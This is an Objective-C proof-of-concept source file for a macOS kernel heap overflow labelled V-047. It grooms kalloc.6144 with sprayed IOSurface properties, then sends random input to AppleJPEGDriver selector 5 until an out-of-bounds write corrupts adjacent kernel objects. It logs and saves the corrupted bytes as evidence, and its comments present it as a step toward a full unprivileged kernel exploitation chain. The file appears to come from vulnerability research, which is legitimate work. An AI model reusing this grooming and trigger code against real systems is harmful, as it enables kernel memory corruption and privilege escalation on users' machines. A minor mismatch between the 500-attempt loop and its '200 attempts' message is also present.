/*
 * v047_heap_chain.m — V-047 Heap Groom + IOSurface Corruption PoC
 *
 * Demonstrates that V-047's OOB heap write can corrupt adjacent
 * kernel objects (IOSurface properties) in kalloc.6144.
 *
 * Strategy:
 *   1. Spray IOSurface properties (OSData blobs) into kalloc.6144
 *   2. Create holes by deleting specific properties
 *   3. Trigger V-047 OOB write — overflow lands in adjacent IOSurface data
 *   4. Read back IOSurface properties — detect corruption
 *
 * If corruption is detected, this proves:
 *   - Attacker controls WHAT is written (input struct data)
 *   - Attacker controls WHERE it lands (heap groom places target)
 *   - Kernel objects can be corrupted from unprivileged
 *   → Full exploitation chain is viable
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -O2 -fobjc-arc -o v047_heap_chain v047_heap_chain.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>

/* kalloc.6144 target: property value sized to land in this zone.
 * kalloc.6144 serves allocations from 4097 to 6144 bytes.
 * We use 5120 bytes (0x1400) — comfortably in kalloc.6144. */
#define SPRAY_SIZE 5120
#define SPRAY_COUNT 512
#define CANARY_BYTE 0x42  /* 'B' — our canary pattern */

static int logfd = -1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

int main(int argc, char **argv) {
    logfd = open("/Users/dmaynor/v047-heap-chain.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 Heap Groom + IOSurface Corruption Chain ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* --------------------------------------------------------
     * Step 1: Create IOSurface for property spray
     * -------------------------------------------------------- */
    logmsg("[Step 1] Creating IOSurface for property spray...\n");

    NSDictionary *surfProps = @{
        (id)kIOSurfaceWidth: @64,
        (id)kIOSurfaceHeight: @64,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,  /* BGRA */
    };
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)surfProps);
    if (!surf) {
        logmsg("[FAIL] IOSurfaceCreate failed\n");
        return 1;
    }
    uint32_t surfID = IOSurfaceGetID(surf);
    logmsg("[+] IOSurface created: ID=%u\n", surfID);

    /* --------------------------------------------------------
     * Step 2: Spray IOSurface properties into kalloc.6144
     *
     * Each IOSurfaceSetValue with an NSData of SPRAY_SIZE bytes
     * creates an OSData kernel object in kalloc.6144.
     * Fill with canary pattern (0x42) so we can detect corruption.
     * -------------------------------------------------------- */
    logmsg("[Step 2] Spraying %d properties (%d bytes each) into kalloc.6144...\n",
           SPRAY_COUNT, SPRAY_SIZE);

    uint8_t *canary = malloc(SPRAY_SIZE);
    memset(canary, CANARY_BYTE, SPRAY_SIZE);

    for (int i = 0; i < SPRAY_COUNT; i++) {
        /* Embed index at start for identification */
        *(uint32_t *)canary = i;
        *(uint32_t *)(canary + 4) = 0xDEADBEEF;  /* magic marker */

        NSString *key = [NSString stringWithFormat:@"spray_%d", i];
        NSData *val = [NSData dataWithBytes:canary length:SPRAY_SIZE];
        IOSurfaceSetValue(surf, (__bridge CFStringRef)key,
                          (__bridge CFTypeRef)val);
    }
    logmsg("[+] Spray complete: %d objects in kalloc.6144\n", SPRAY_COUNT);

    /* --------------------------------------------------------
     * Step 3: Create holes in the spray
     *
     * Delete every other property in the middle of the spray
     * to create alternating allocated/free slots. The V-047
     * allocation will land in one of the free slots, adjacent
     * to a surviving canary property.
     * -------------------------------------------------------- */
    logmsg("[Step 3] Creating holes (deleting even-indexed properties 200-300)...\n");

    int holes = 0;
    for (int i = 200; i < 300; i += 2) {
        NSString *key = [NSString stringWithFormat:@"spray_%d", i];
        IOSurfaceRemoveValue(surf, (__bridge CFStringRef)key);
        holes++;
    }
    logmsg("[+] Created %d holes in kalloc.6144\n", holes);

    /* --------------------------------------------------------
     * Step 4: Open AppleJPEGDriver and trigger V-047 OOB write
     *
     * The driver's startEncoderExt (sel 5) allocates in kalloc.6144.
     * With the heap groomed, this allocation lands in one of our
     * holes — adjacent to a canary IOSurface property.
     *
     * We use random input (not 0xFF) with controlled data region
     * to trigger the OOB without necessarily hitting NULL deref.
     * The data region contains "CORRUPT!" pattern.
     * -------------------------------------------------------- */
    logmsg("[Step 4] Opening AppleJPEGDriver...\n");

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { logmsg("[FAIL] AppleJPEGDriver not found\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        logmsg("[FAIL] IOServiceOpen: 0x%08x\n", kr);
        return 1;
    }
    logmsg("[+] AppleJPEGDriver opened\n");

    /* Build multiple trigger inputs with different random prefixes
     * but controlled data region. Try multiple times — the OOB
     * is probabilistic (depends on which kalloc.6144 slot we get). */
    logmsg("[Step 4b] Sending V-047 trigger inputs (sel 5, random prefix, CORRUPT! data)...\n");
    logmsg("          Each attempt may or may not OOB into our canary.\n");
    logmsg("          If kernel panics, last logged attempt is the trigger.\n\n");

    uint8_t input[4096];
    uint8_t output[4096];

    /* Fully random input — the OOB only triggers when random values
     * pass all validation checks. We mark the last 512 bytes with
     * our "CORRUPT!" pattern so it's identifiable in crash registers
     * or heap dumps, while leaving the control fields random. */

    for (int attempt = 0; attempt < 500; attempt++) {
        /* Fully random — this is what triggers the OOB */
        arc4random_buf(input, sizeof(input));

        /* With PGZ disabled (-no_pgz boot-arg), OOB writes are silent.
         * Only NULL deref (huge resize → failed alloc) still panics.
         * Cap resize to avoid NULL but allow OOB:
         * If the random value at 0x7C is > 0x10000, mask it down.
         * This still allows large-enough values to trigger OOB
         * while preventing the billion-element allocation that NULLs. */
        uint32_t resize = *(uint32_t *)(input + 0x7C);
        if (resize > 0x10000)
            *(uint32_t *)(input + 0x7C) = resize & 0xFFFF;

        /* Stamp last 512 bytes with identifiable pattern */
        for (int j = 4096 - 512; j < 4096 - 7; j += 8) {
            memcpy(input + j, "CORRUPT!", 8);
        }

        char line[128];
        snprintf(line, sizeof(line),
                 "attempt=%d sel=5 prefix=random data=CORRUPT!\n", attempt);
        if (logfd >= 0) {
            write(logfd, line, strlen(line));
            fcntl(logfd, F_FULLFSYNC);
        }

        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);

        if (attempt % 50 == 0)
            logmsg("  attempt %d: 0x%08x\n", attempt, kr);

        /* --------------------------------------------------------
         * Step 5: Check canaries for corruption
         *
         * After each V-047 attempt, read back the odd-indexed
         * properties (the ones we kept) and check if any have
         * been corrupted by the OOB write.
         * -------------------------------------------------------- */
        for (int i = 201; i < 300; i += 2) {
            NSString *key = [NSString stringWithFormat:@"spray_%d", i];
            CFTypeRef val = IOSurfaceCopyValue(surf, (__bridge CFStringRef)key);
            if (!val) continue;

            if (CFGetTypeID(val) == CFDataGetTypeID()) {
                CFDataRef data = (CFDataRef)val;
                const uint8_t *bytes = CFDataGetBytePtr(data);
                CFIndex len = CFDataGetLength(data);

                if (len >= 8) {
                    uint32_t idx = *(uint32_t *)bytes;
                    uint32_t magic = *(uint32_t *)(bytes + 4);

                    /* Check if magic marker was overwritten */
                    if (magic != 0xDEADBEEF) {
                        logmsg("\n!!! CORRUPTION DETECTED !!!\n");
                        logmsg("  Property: spray_%d\n", i);
                        logmsg("  Expected magic: 0xDEADBEEF\n");
                        logmsg("  Got magic:      0x%08x\n", magic);
                        logmsg("  Expected index: %d\n", i);
                        logmsg("  Got index:      %u\n", idx);
                        logmsg("  First 32 bytes: ");
                        for (int b = 0; b < 32 && b < len; b++)
                            logmsg("%02x", bytes[b]);
                        logmsg("\n");
                        logmsg("  Attempt: %d\n", attempt);
                        logmsg("\n  >>> KERNEL HEAP CORRUPTION PROVEN <<<\n");
                        logmsg("  Attacker-controlled data overwrote adjacent\n");
                        logmsg("  IOSurface property in kalloc.6144.\n\n");

                        /* Save evidence */
                        int evfd = open("/Users/dmaynor/v047-corruption-evidence.bin",
                                        O_WRONLY | O_CREAT | O_TRUNC, 0644);
                        if (evfd >= 0) {
                            write(evfd, bytes, len);
                            close(evfd);
                        }

                        CFRelease(val);
                        IOServiceClose(conn);
                        CFRelease(surf);
                        close(logfd);
                        return 0;
                    }

                    /* Check if canary bytes in body were overwritten */
                    for (int b = 8; b < len; b++) {
                        if (bytes[b] != CANARY_BYTE) {
                            logmsg("\n!!! CANARY CORRUPTION at byte %d !!!\n", b);
                            logmsg("  Property: spray_%d\n", i);
                            logmsg("  Expected: 0x%02x\n", CANARY_BYTE);
                            logmsg("  Got:      0x%02x\n", bytes[b]);
                            logmsg("  Context (bytes %d-%d): ", b-4 > 8 ? b-4 : 8, b+8 < len ? b+8 : (int)len-1);
                            for (int c = (b-4 > 8 ? b-4 : 8); c < (b+8 < len ? b+8 : len); c++)
                                logmsg("%02x", bytes[c]);
                            logmsg("\n");
                            logmsg("  Attempt: %d\n", attempt);

                            /* Check if it contains our CORRUPT! pattern */
                            if (bytes[b] == 'C' || bytes[b] == 'O' || bytes[b] == 'R') {
                                logmsg("  >>> ATTACKER PATTERN DETECTED IN CANARY <<<\n");
                            }

                            logmsg("\n  >>> HEAP OVERFLOW INTO ADJACENT OBJECT PROVEN <<<\n\n");

                            int evfd = open("/Users/dmaynor/v047-corruption-evidence.bin",
                                            O_WRONLY | O_CREAT | O_TRUNC, 0644);
                            if (evfd >= 0) {
                                write(evfd, bytes, len);
                                close(evfd);
                            }

                            CFRelease(val);
                            IOServiceClose(conn);
                            CFRelease(surf);
                            close(logfd);
                            return 0;
                        }
                    }
                }
            }
            CFRelease(val);
        }
    }

    logmsg("\n[*] 200 attempts complete. No corruption detected in canaries.\n");
    logmsg("[*] The OOB may have landed in non-canary allocations.\n");
    logmsg("[*] Try increasing SPRAY_COUNT or running again.\n");

    IOServiceClose(conn);
    CFRelease(surf);
    close(logfd);
    free(canary);
    return 0;
}
